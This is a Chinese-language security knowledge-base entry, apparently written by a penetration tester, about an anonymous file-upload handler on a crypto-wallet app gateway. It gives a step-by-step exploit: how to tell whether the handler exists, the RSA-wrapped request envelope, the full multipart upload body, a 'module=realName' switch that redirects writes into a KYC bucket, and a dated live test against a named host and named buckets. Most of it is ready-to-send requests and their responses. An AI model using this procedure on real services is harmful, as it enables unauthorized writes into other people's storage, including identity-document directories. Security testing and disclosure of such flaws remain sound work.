# 游客命名空间第二个匿名 handler：/wallet/attach/tourists/fastDfsChunkUpload

> 同一网关的已知条目是 `/attach/tourists/upload`（kb#39608，AES-256-ECB + encrypt-key 信封）。
> 本条是**同一 `/attach/tourists/**` 白名单段下的另一个 handler**，走 App RSA 信封，
> 且带 `module` → 目标桶的切换能力。两条互补，遇到同类网关两个都要试。

## 1. handler 存在性判据（通用，可在同族网关上批量枚举）

内层 GET 打一个 POST-only handler 不会 405，而是被业务层回「方法不支持」：

| 内层 GET 结果 | 判定 |
|---|---|
| HTTP 200 外壳，解密 `{"code":500,"message":"该方法不支持GET请求方法"}` | handler **已注册**，且 tourists 段**匿名放行** |
| `{"status":404,"message":"No message available"}` | handler **未注册**（阴性对照，用随机叶 `zz<rand>` 打） |

实测：`/wallet/attach/tourists/fastDfsChunkUpload` → 500 该方法不支持GET请求方法；
`/wallet/attach/tourists/zz<rand>` → 404 No message available。
同批候选名 uploadFiles / save/ossFile / uploadFile / chunkUpload / fastDfsUpload / ossFile / saveOssFile / uploadChunk → 全 404。

补充判据：内层 POST 空体 `contentType=application/json` → 500 `{"code":500,"message":"该方法不支持application/json媒体类型"}`，说明该 handler 只接受 multipart。

## 2. 入口与信封

```http
POST https://<HOST>/api/<任意UUID> HTTP/1.1
encrypt_router: wallet
encrypt_version: 1.0
Content-Type: text/plain

<RSA_PKCS1(pub, innerJSON)>
```

```json
// innerJSON
{"method":"POST",
 "path":"/wallet/attach/tourists/fastDfsChunkUpload",
 "data":"<原始 multipart 字符串>",
 "contentType":"multipart/form-data; boundary=----X",
 "params":{"uid":"0"},
 "timestamp":<ms>,
 "token":"",
 "uid":"0",
 "platform":"android"}
```

响应同样需 RSA 私钥解密。公钥/私钥取自目标品牌 APK（公开可分发文件，不是凭据）。
`/MaILucV5CZ` 等 10 位随机命名空间前缀与该 `/wallet/` 前缀在服务端指向同一 handler，两者都可打。

## 3. 零凭证 multipart 上传

multipart 部件（`data` 内，不要再 base64 一层）：

```
------X
Content-Disposition: form-data; name="chunkNumber"

1
------X
Content-Disposition: form-data; name="chunkSize"

<len>
------X
Content-Disposition: form-data; name="totalChunks"

1
------X
Content-Disposition: form-data; name="md5"

<md5hex>
------X
Content-Disposition: form-data; name="name"

artex-probe-<rand>.png
------X
Content-Disposition: form-data; name="uid"

0
------X
Content-Disposition: form-data; name="file"; filename="artex-probe-<rand>.png"
Content-Type: image/png

<canary bytes>
------X--
```

成功回显（解密后）：

```json
{"code":200,
 "data":"https://<BUCKET>.oss-accelerate.aliyuncs.com/wallet/other/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png",
 "message":"SUCCESS"}
```

对象 key 规则：`wallet/<module>/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.<ext>`，`module` 缺省 `other`。

## 4. `module` 切换目标桶（KYC）

同一请求追加表单字段：

```
------X
Content-Disposition: form-data; name="module"

realName
------X--
```

→ data 变成另一只桶上的 KYC 目录：

```json
{"code":200,
 "data":"https://<KYC_BUCKET>.oss-accelerate.aliyuncs.com/wallet/realName/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png",
 "message":"SUCCESS"}
```

`module` 是后端白名单，非白名单值（如 `module=zzrandom`）→ 500「数据错误，未知模块」。
注意：本族里 `module` 不仅改 key 前缀，还能把落点切到**另一只桶**——所以发现 module 可写 realName 时，要分别验证两只桶的回读与 ACL。

## 5. 证明「借的是服务端 OSS 凭据」

```http
PUT /sec-test/probe.txt HTTP/1.1
Host: <BUCKET>.oss-accelerate.aliyuncs.com

WRITE-TEST
-> 403 <Code>AccessDenied</Code> ... because of bucket acl.
GET /?list-type=2&max-keys=1  -> 403
GET /?acl                     -> 403
```

桶 ACL 私有、匿名无写权，唯一匿名写入口是应用接口 ⇒ 应用持有 OSS AK/SK（或 STS）代写。

## 6. 判据与边界

成立三件套：
1. 零 Cookie/零 Token 的 multipart POST → `200` + `code:200` + OSS URL；
2. 该 URL 匿名 GET → `200`，内容与上传字节一致（若通道重写了非 ASCII，用纯 ASCII canary 判）；
3. 同桶匿名 PUT/`?acl`/`?list-type=2` → `403`。

已核边界（阴性，别重复试）：
- `name=.html/.jsp/.png.html/.svg` → 500「非合理文件类型」⇒ 落不了脚本/HTML，不构成存储型 XSS、不构成 RCE。
- `name=../../x.png`、`sub/x.png` → 200，但 key 仍被重写为 `wallet/<module>/tourists/<yyyymmdd>/<date>-<snowflake>.<ext>` ⇒ 不可穿越、不可覆盖既有对象。
- 因此危害上限 = 非预期内容写入（含 KYC 目录）+ 存储/内容污染，不是命令执行。

## 7. 实测实例（2026-11-19）

- HOST `https://aaa.cichhhtx.cc`，handler `/wallet/attach/tourists/fastDfsChunkUpload`（`/MaILucV5CZ` 前缀同）
- 默认桶 `6sd23g3r`（`wallet/other/tourists/...`）；`module=realName` → 桶 `65dasg3d`（`wallet/realName/tourists/...`）
- 零 Cookie/零 Token，直接连（--noproxy），1.2–1.5s/req
- 回读：`ARTEX_CANARY_7b855af5`（21B，普通桶）、`ARTEX_CANARY_9f6a47aa`（KYC 桶）均匿名 200
- 对照：同批已知匿名 handler `/wallet/attach/tourists/upload` 也 200 落 `ghdf32s1` 桶并回读 canary ⇒ 信封+multipart 链路正常，排除通道伪影